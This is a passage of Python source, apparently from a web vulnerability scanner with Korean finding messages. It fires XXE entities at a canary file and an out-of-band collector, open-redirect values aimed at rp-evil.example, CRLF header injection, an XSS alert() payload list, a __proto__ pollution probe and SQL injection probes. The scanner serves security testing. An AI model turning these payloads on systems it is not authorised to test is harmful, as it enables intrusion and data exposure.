    a = scan.client.send(method, path, me, {"Content-Type": "application/xml"}, xml.encode())
    if a.status not in (0, 415):
        scan.reach("xxe", r, where)
    if scan.canary["secret"] in a.text:
        scan.found("xxe", where, "XML이 가리킨 시험용 파일의 내용이 응답에 나왔습니다.", show,
                   cut(a.text, scan.canary["secret"]))


XML_NAME = re.compile(r"xml|soap|feed|rss|svg|xslt", re.IGNORECASE)


def xxe_field(scan, r, p):
    """XML inside one field of a form."""
    if not XML_NAME.search(p[1]) and not str(r.value(p)).lstrip().startswith("<"):
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("xxe", r, where)
    t = scan.token("xxe", where, "XML이 가리킨 주소로 대상 서버가 요청을 보냈습니다.", "")
    for entity in (f"file://{scan.canary['text_path']}", f"{COLLECTOR}/{t}"):
        value = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY f SYSTEM "{entity}">]><r>&f;</r>'
        scan.pending[t] = (*scan.pending[t][:3], r.show(p, value, session=me), "")
        a = r.send(scan.client, me, p, value)
        if scan.canary["secret"] in a.text:
            scan.found("xxe", where, "XML이 가리킨 시험용 파일의 내용이 응답에 나왔습니다.",
                       r.show(p, value, session=me), cut(a.text, scan.canary["secret"]))
            return


def xxe_known(scan, r, where):
    me, normal = scan.me(), scan.baseline(r)
    scan.reach("xxe", r, where)
    root = re.search(r"<([A-Za-z_][\w.:-]*)", re.sub(r"<\?.*?\?>", "", r.xml)).group(1)
    inner = re.sub(r"<\?.*?\?>|<!DOCTYPE[^>]*>", "", r.xml, flags=re.DOTALL)
    file = f'<!ENTITY f SYSTEM "file://{scan.canary["text_path"]}">'
    for kind in ("file", "request", "parameter"):
        t = scan.token("xxe", where, "XML이 가리킨 주소로 대상 서버가 요청을 보냈습니다.", "")
        doctype = {"file": file, "request": f'<!ENTITY f SYSTEM "{COLLECTOR}/{t}">',
                   "parameter": f'<!ENTITY % h SYSTEM "{COLLECTOR}/{t}"> %h;'}[kind]
        filled = inner if kind == "parameter" else re.sub(r">([^<>]*)</", ">&f;</", inner)
        q = clone(r, {})
        q.body, q.xml = None, f'<?xml version="1.0"?><!DOCTYPE {root} [{doctype}]>{filled}'
        scan.pending[t] = (*scan.pending[t][:3], q.show(session=me), "")
        a = q.send(scan.client, me)
        if scan.canary["secret"] in a.text and scan.canary["secret"] not in normal.text:
            scan.found("xxe", where, "XML이 가리킨 시험용 파일의 내용이 응답에 나왔습니다.", q.show(session=me),
                       cut(a.text, scan.canary["secret"]))
            return


def leaves(location):
    """Does a browser that is sent to LOCATION end up on our site? It reads \\ as / and drops tabs."""
    loc = re.sub(r"[\t\r\n]", "", location).replace("\\", "/")
    return bool(re.match(r"(https?:)?/{2,}rp-evil\.example", loc))


AFTER_LOGIN = ("redirect_to", "next", "redirect", "return_to", "returnUrl", "return_url", "url")


def login_redirect(scan):
    """Many programs keep the address from the login page and use it only once the login was good."""
    account = next((a for a in scan.accounts if not a.headers and a.login.body), None)
    if account is None:
        return
    r = account.login
    page = r.page or r.path
    known = [k for x in scan.surface.reqs.values() if x.path == page for k in x.query if REDIRECT_NAMES.search(k)]
    for name in list(dict.fromkeys([*known, *AFTER_LOGIN]))[:8]:
        for value in ("http://rp-evil.example/", "//rp-evil.example/", "/\\rp-evil.example/", "/rp/../\\rp-evil.example/"):
            q = clone(r, r.body, query={**r.query, name: value})
            q.page = page + ("&" if "?" in page else "?") + f"{name}={quote(value, safe='')}"
            where = f"{r.method} {r.path} [query:{name}]"
            scan.mark("open-redirect", where)
            with scan.client.written():
                scan.client.token_pages.pop(q.key, None)  # the page as it was opened without this address
                s, fresh = q.renewed(scan.client, None)  # the page may keep the address in a cookie
                scan.client.token_pages.pop(q.key, None)
                q.renew = ()
                a = q.send(scan.client, s, body=fresh)
            loc = a.header("location")
            if a.status in range(300, 400) and leaves(loc):
                scan.found("open-redirect", where, f"로그인 화면의 주소에 `{name}={value}`를 붙이고 로그인하자 응답이 `{loc}`로 "
                           "이동시켰습니다. 브라우저는 이것을 다른 사이트의 주소로 읽습니다.", f"GET {q.page}\n\n{r.method} {r.path} (올바른 계정으로 로그인)",
                           f"HTTP {a.status}\nLocation: {loc}")
                return


def redirect_and_headers(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    if r.method == "GET" and p[0] == "query":
        likely = REDIRECT_NAMES.search(p[1]) or scan.baseline(r).status in range(300, 400)
        scan.reach("open-redirect", r, where)
        # an allow list that only looks for its own address anywhere in the value
        known = v if v.startswith("http") else ""
        for value in ("http://rp-evil.example/", "//rp-evil.example/", "/\\rp-evil.example/",
                      "https:rp-evil.example/", "/rp/../\\rp-evil.example/", "/\t/rp-evil.example/", *([f"http://rp-evil.example/?x={known}"] if known
                                                  else []))[:None if likely else 1]:
            a = r.send(scan.client, me, p, value)
            loc = a.header("location")
            if leaves(loc):
                scan.found("open-redirect", where,
                           f"`{value}`를 넣자 응답이 `{loc}`로 이동시켰습니다.",
                           r.show(p, value, session=me), f"HTTP {a.status}\nLocation: {loc}")
                break
    scan.reach("crlf", r, where)
    for sep in ("\r\n", "\n", "\u560d\u560a"):
        a = r.send(scan.client, me, p, f"{v}{sep}X-Rp-Injected: 1")
        if a.header("x-rp-injected"):
            scan.found("crlf", where, "줄바꿈 뒤에 넣은 `X-Rp-Injected` 헤더가 응답에 생겼습니다.",
                       r.show(p, f"{v}{sep}X-Rp-Injected: 1", session=me),
                       "\n".join(f"{k}: {x}" for k, x in a.headers))
            return


def reflected(scan, r, p):
    """Find raw echoes; the browser decides later whether a script really runs."""
    if not base_ok(scan, r):
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("xss-reflected", r, where)
    a = r.send(scan.client, me, p, MARKUP)
    kind = a.kind or "text/html"
    if ("html" in kind or r.method == "GET" and "svg" in kind) and MARKUP in a.text:
        with scan.lock:
            scan.xss.append((r, p))
    elif "html" in kind:
        b = r.send(scan.client, me, p, "rp'q1\";z")
        if "rp'q1" in b.text or 'q1";z' in b.text:
            with scan.lock:
                scan.xss.append((r, p))
        elif r.method == "GET" and AS_LINK.search(r.send(scan.client, me, p, "rplink7:x").text):
            with scan.lock:
                scan.links.append((r, p))


XSS = ["<img src=x onerror=alert(`{t}`)>",
       "\"'><img src=x onerror=alert('{t}')>", "<script>alert('{t}')</script>",
       "</script><script>alert('{t}')</script>", "';alert('{t}');//", "\";alert('{t}');//",
       "</text><script>alert('{t}')</script><text>",  # in a picture made of text
       "\" autofocus onfocus=\"alert('{t}')", "' autofocus tabindex=1 onfocus='alert(`{t}`)"]
AS_LINK = re.compile(r"""(?:href|src|action)\s*=\s*["']?rplink7:x""")


def verify_reflected(scan):
    # a value that every page shows must not use up the room of the forms that only one page has
    turn, order = Counter(), []
    for r, p in scan.xss:
        turn[r.method, p] += 1
        order.append((turn[r.method, p], len(order), r, p))
    scan.each_page(runs_script, [(r, p) for _, _, r, p in sorted(order, key=lambda x: x[:2])][:250])
    scan.each_page(runs_link, scan.links[:40])


def runs_link(scan, r, p):
    """The value is the address of a link: a script address runs when someone clicks it."""
    t = "rpx" + str(random.randint(10**7, 10**8))
    value = f"javascript:alert({t[3:]})"
    ran, shot = scan.browser.script_runs(r.build(p, value)[1], t[3:], r.ready(scan.client, scan.me()), click=True,
                                            referer=r.came_from)
    if ran:
        scan.found("xss-reflected", scan.where(r, p), "입력값이 링크 주소가 됩니다. `javascript:` 주소를 넣고 그 링크를 누르자 "
                   "스크립트가 실행되어 알림창이 떴습니다.", r.show(p, value, session=scan.me()), shot=shot)


def runs_script(scan, r, p):
    where = scan.where(r, p)
    for shape in XSS:
        t = "rpx" + str(random.randint(10**7, 10**8))
        value = shape.format(t=t)
        shot, near = "", False
        me = r.ready(scan.client, scan.me())
        if r.method == "GET":
            ran, shot = scan.browser.script_runs(r.build(p, value)[1], t, me, referer=r.came_from)
        elif r.kind != "json":
            ran, shot = scan.browser.form_runs(r, {**r.body, p[1]: value}, t, me)
            if not ran and me and me.cookies:
                ran, shot = scan.browser.form_runs(r, {**r.body, p[1]: value}, t, me, home=True)
                near = ran
        else:
            break  # a page cannot send JSON to another site by itself
        if ran:
            scan.found("xss-reflected", where,
                       "실제 브라우저로 열자 넣은 스크립트가 실행되어 알림창이 떴습니다."
                       + (" 다른 사이트에서 보낸 요청에는 브라우저가 로그인 쿠키를 붙이지 않아, 이 사이트 안에서 보냈을 때만 "
                          "실행됐습니다." if near else ""),
                       r.show(p, value, session=me), severity="medium" if near else "", shot=shot)
            break


def host_header(scan, r):
    if r.method != "GET" or scan.baseline(r).status == 0:
        return
    where = scan.where(r)
    scan.mark("host-header", where)
    for name in ("X-Forwarded-Host", "Host"):
        a = r.send(scan.client, scan.me(), headers={name: "rp-evil.example"})
        m = re.search(r"""(?:href|src|action)=["']?(?:https?:)?//rp-evil\.example""", a.text)
        loc = a.header("location")
        if m or "//rp-evil.example" in loc:
            with scan.lock:  # one setting of the program shows on every page: five of them tell it all
                same = [f for (c, _), f in scan.findings.items() if c == "host-header" and f"`{name}`" in f["proof"]]
                if len(same) >= 5:
                    said = re.search(r" 같은 일이 다른 화면 (\d+)개에서도 일어납니다\.$", same[0]["proof"])
                    n = int(said.group(1)) if said else 0
                    same[0]["proof"] = same[0]["proof"][:said.start() if said else None] + f" 같은 일이 다른 화면 {n + 1}개에서도 일어납니다."
                    return
            scan.found("host-header", where, f"`{name}` 헤더의 값이 응답의 "
                       + ("이동 주소" if loc else "링크") + "에 그대로 쓰였습니다.",
                       r.show(session=scan.me()) + f"\n{name}: rp-evil.example",
                       loc or cut(a.text, m.group(0)),
                       "low" if name == "Host" else "")
            return


def proto_pollution(scan, r):
    """Changes only how the server indents JSON, and puts it back."""
    if r.kind != "json" or not r.writes or not base_ok(scan, r):
        return
    where, me = scan.where(r), scan.me()
    probe = next((x for x in scan.surface.reqs.values() if x.method == "GET" and not x.path_params
                  and (scan.baseline(x).json() is not None)), None)
    if probe is None:
        return
    scan.reach("proto-pollution", r, where)
    before = probe.send(scan.client, me).text
    r.send(scan.client, me, body={"__proto__": {"json spaces": 7}})
    after = probe.send(scan.client, me).text
    if "\n       \"" in after and "\n       \"" not in before:
        scan.found("proto-pollution", where, "`__proto__`에 넣은 값 때문에 다른 요청의 응답 들여쓰기가 "
                   "7칸으로 바뀌었습니다.", r.show(body={"__proto__": {"json spaces": 7}}, session=me),
                   after[:300])
        r.send(scan.client, me, body={"__proto__": {"json spaces": 0}})


def restore(scan, reqs):
    """Put back the records that attacks on update requests overwrote."""
    for r in reqs:
        if r.method in ("PUT", "PATCH") and r.path_params and scan.baseline(r).ok:
            r.send(scan.client, scan.me())


def telling(scan, points):
    """What a field is called says what it is for. Those attacks go first: a large target may use up the time."""
    from .interpret import CODE_NAMES, code

    def named(pattern):
        return [x for x in points if re.search(pattern, x[1][1])]

    address = r"(?i)ur[il]s?$|href|webhook|callback|endpoint|feed|proxy|^(site|host|src|import)$"
    # no answer at all to the normal request: it may be waiting for an address that cannot be reached from here
    mute = [(r, p) for r in scan.safe() if scan.baseline(r).status == 0 for p in r.points() if re.search(address, p[1])]
    scan.pool(ssrf, [*named(address), *mute[:20]])
    if "write" not in scan.deny:
        from .uploads import document  # uploads imports this module

        turns = re.compile(r"(?i)convert|import|render|preview|print|html|markdown|svg|document|pdf")
        scan.pool(document, sorted((r for r in scan.safe() if r.files), key=lambda r: not turns.search(r.path))[:100])
    scan.pool(path_traversal, named(r"(?i)file|path|^(dir|folder|template)$"))
    # an address that says it looks at, tries or works out what it is given
    works = [x for x in points if x[0].writes and x[1][0] == "body" and x not in named(CODE_NAMES)
             and re.search(r"(?i)valid|eval|exec|calc|preview|render|parse|check|query|(?<![a-z])(test|run)", x[0].path)]
    scan.pool(code, [*named(CODE_NAMES), *works[:30]])
    scan.pool(sqli_error, named(r"(?i)column|^(sort|order)(_?by|field)?$"))


def sqli_name(scan, r):
    """The name of a parameter as the name of a column: ?anything=1 filters the list by `anything`."""
    if r.method != "GET" or r.path_params or not scan.baseline(r).ok or scan.baseline(r).json() is None:
        return
    where, me = f"{r.key} [query:(이름)]", scan.me()
    scan.mark("sqli-error", where)
    if SQL_ERRORS.search(scan.baseline(r).text):
        return
    name = "rp" + secrets.token_hex(3)

    def ask(n):
        return clone(r, r.body, {**r.query, n: "1"}).send(scan.client, me)

    for q in ("'", '"', "`"):
        a = ask(name + q)
        m = SQL_ERRORS.search(a.text)
        if m and not SQL_ERRORS.search(scan.client.send("GET", r.path, me).text):
            q_ = clone(r, r.body, {**r.query, name + q: "1"})
            scan.found("sqli-error", where, f"주소에 붙인 변수의 이름에 `{q}`를 넣자 데이터베이스 오류 \"{m.group(0)[:80]}\"가 나왔습니다. "
                       "변수의 이름이 SQL 문장에 그대로 들어갑니다.", q_.show(session=me), cut(a.text, m.group(0)))
            return


def run_steps(scan):
    """What takes other requests in front of it. Each attack is a whole visit, so the most telling ones come first."""
    from .flow import shown_later

    scan.xss, scan.links, scan.slow, scan.unsure = [], [], [], []
    points = [(r, p) for r in scan.surface.steps.values() for p in r.points()]
    plain, watched = [x for x in points if not x[0].after], [x for x in points if x[0].after]
    scan.pool(sqli_error, points)
    scan.pool(reflected, plain)
    scan.each_page(runs_script, scan.xss[:40])
    scan.each_page(shown_later, [(r, p) for r, p in watched if p[0] == "body" and isinstance(r.value(p), str)])
    scan.pool(sqli_time, points, workers=4)
    verify_timed(scan)
    for fn in (sqli_boolean, computed, path_traversal):
        scan.pool(fn, plain)
    for fn in (computed, path_traversal):
        scan.pool(fn, watched)


def halves(scan, first, second):
    """Run FIRST in half of the time at most, then SECOND, then what FIRST did not get to."""
    end, late = scan.until, []
    now = time.time()
    scan.until = now + (end - now) / 2 if any(those for _, those in second) else end
    for fn, those in first:
        before = scan.cut
        scan.pool(fn, those)
        if scan.cut > before and end > scan.until:
            scan.cut = before
            late.append((fn, those))
    scan.until = end
    for fn, those in second + late:
        scan.pool(fn, those)


FITTING = {path_traversal: re.compile(FILE_NAMES.pattern + "|" + CHOSEN.pattern + "|dir|image|img|lang", re.IGNORECASE),
           ssrf: re.compile(r"ur[il]|link|host|src|source|feed|proxy|hook|endpoint|location|remote|server|site|domain|image|avatar", re.IGNORECASE),
           redirect_and_headers: REDIRECT_NAMES,
           computed: re.compile(r"cmd|command|exec|template|tpl|expr|formula|host|^ip|ping|code|script", re.IGNORECASE),
           sqli_error: re.compile(r"sort|order|^id$|filter|search|where|group|column|field|query", re.IGNORECASE)}


def first(scan):
    """What the code of the program does something with, before anything else can use up the time."""
    from .interpret import code

    scan.early = set()
    points = [x for x in scan.points() if x[0].key in scan.hot and x[1][0] != "path"
              and scan.baseline(x[0]).status not in (401, 402, 403, 405)]
    each = Counter()
    for r, p in points:
        each[r.key] += 1
    points = sorted(points, key=lambda x: each[x[0].key])[:300]  # one with few values does more with each of them
    if points:
        scan.log(f"코드에서 값을 위험한 곳에 쓰는 요청 {len({r.key for r, _ in points})}개를 먼저 공격")
    attacks = (path_traversal, ssrf, redirect_and_headers, sqli_error, computed, rendered, sqli_boolean, code)
    left = {fn: list(points) for fn in attacks}

    def send(chosen):
        for writes in (False, True):
            for fn in attacks:
                those = [x for x in left[fn] if x[0].writes == writes and chosen(fn, x[1][1])]
                before = scan.cut
                scan.pool(fn, those)
                if scan.cut == before:
                    scan.early |= {(fn.__name__, scan.where(*x)) for x in those}
                left[fn] = [x for x in left[fn] if x not in those]

    send(lambda fn, name: fn in FITTING and FITTING[fn].search(name))  # the names say what is done with the values
    send(lambda fn, name: True)
    scan.collect()


def run(scan):
    from .config import errors  # config imports this module

    points = scan.points()
    # what reached a database or a command first: a large target may use up the time
    points.sort(key=lambda x: (scan.where(*x) not in scan.inside.reached, x[0].key not in scan.hot))
    # behind a wall most attacks cannot arrive: send the few that still might, skip the slow ones
    open_ = [(r, p) for r, p in points if scan.baseline(r).status not in (401, 402, 403, 404, 405)]
    reqs = scan.safe()
    scan.log(f"인젝션: 입력 지점 {len(points)}곳 (정상 요청이 되는 곳 {len(open_)})")
    scan.pool(sqli_login, reqs)
    # a few requests for the whole target
    login_redirect(scan)
    tops = {"", *("/" + s.split("/")[1] for s in scan.assets if s.count("/") > 1)}
    folders = {*tops, *HOLDERS, *file_folders(scan.surface.files), *extension_folders(scan, sorted(tops))}
    scan.pool(root_traversal, sorted(folders))
    telling(scan, open_)
    scan.pool(sqli_name, reqs)
    # attacks on write requests change the data that reading attacks compare: read first
    def attacks(writes):
        group = [x for x in points if x[0].writes == writes]
        works = [x for x in open_ if x[0].writes == writes]
        return [(sqli_error, group), (reflected, works), (path_traversal, group), (ssrf, group), (rendered, works),
                (computed, works), (sqli_boolean, works), (ldap, group), (xxe_field, group),
                (redirect_and_headers, works), (nosqli, works)]

    def attacks_left(writes):
        return [(fn, [x for x in those if (fn.__name__, scan.where(*x)) not in scan.early]) for fn, those in attacks(writes)]

    halves(scan, attacks_left(False), attacks_left(True))
    again, scan.unsure = scan.unsure, []
    scan.pool(sqli_boolean, again[:60], 1)  # alone this time
    scan.pool(errors, [r for r in reqs if r.writes])
    restore(scan, reqs)
    for fn in (xxe, host_header):
        scan.pool(fn, reqs)
    for fn in (sqli_time, cmdi_time):
        scan.pool(fn, open_, workers=6)
    verify_timed(scan)
    scan.collect()
